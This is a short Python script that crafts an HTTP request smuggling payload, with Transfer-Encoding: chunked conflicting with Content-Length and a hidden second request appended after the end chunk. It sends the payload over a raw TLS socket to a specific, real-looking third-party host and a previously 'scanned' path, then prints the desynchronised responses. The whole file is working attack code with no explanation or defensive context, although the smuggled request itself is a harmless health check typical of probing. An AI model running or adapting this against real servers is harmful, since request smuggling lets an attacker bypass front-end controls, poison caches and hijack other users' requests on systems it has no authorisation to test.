import socket
import ssl
import re

# Target details
host = 'rx-o365.stg01.prv-prodoscore.com'
port = 443
endpoint = '/cert?7OJM=1823736118'  # Use the scanned path

# Smuggled request
smuggled_request = (
    f"POST {endpoint} HTTP/1.1\r\n"
    f"Host: {host}\r\n"
    f"User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36\r\n"
    f"Content-Type: application/x-www-form-urlencoded\r\n"
    f"Transfer-Encoding: chunked\r\n"
    f"Content-Length: 50\r\n"  # Front-end stops here
    "\r\n"
    "f\r\n"  # Chunk size 15
    "okqs2=x&81h4q=x\r\n"  # Legit body
    "0\r\n"  # End chunk
    "\r\n"
    # Smuggled request
    "GET /health HTTP/1.1\r\n"
    f"Host: {host}\r\n"
    "Connection: close\r\n"
    "\r\n"
).encode('utf-8')


def send_smuggled_request():
    # Create raw socket
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.connect((host, port))

    # Wrap with SSL
    context = ssl.create_default_context()
    ssl_sock = context.wrap_socket(sock, server_hostname=host)

    # Send the crafted request
    ssl_sock.sendall(smuggled_request)

    # Receive response
    response = b''
    while True:
        data = ssl_sock.recv(4096)
        if not data:
            break
        response += data

    ssl_sock.close()
    return response.decode('utf-8', errors='ignore')


def split_responses(raw_response):
    # Split by HTTP/1.1 (start of each response)
    responses = re.split(r'(?=HTTP/1\.\d \d{3})', raw_response)
    return [r.strip() for r in responses if r.strip()]


if __name__ == "__main__":
    try:
        raw = send_smuggled_request()
        responses = split_responses(raw)

        for i, resp in enumerate(responses, 1):
            print(f"\n{'='*40}")
            print(f"Response {i}:")
            print(f"{'='*40}")
            print(resp)

    except Exception as e:
        print(f"Error: {e}")
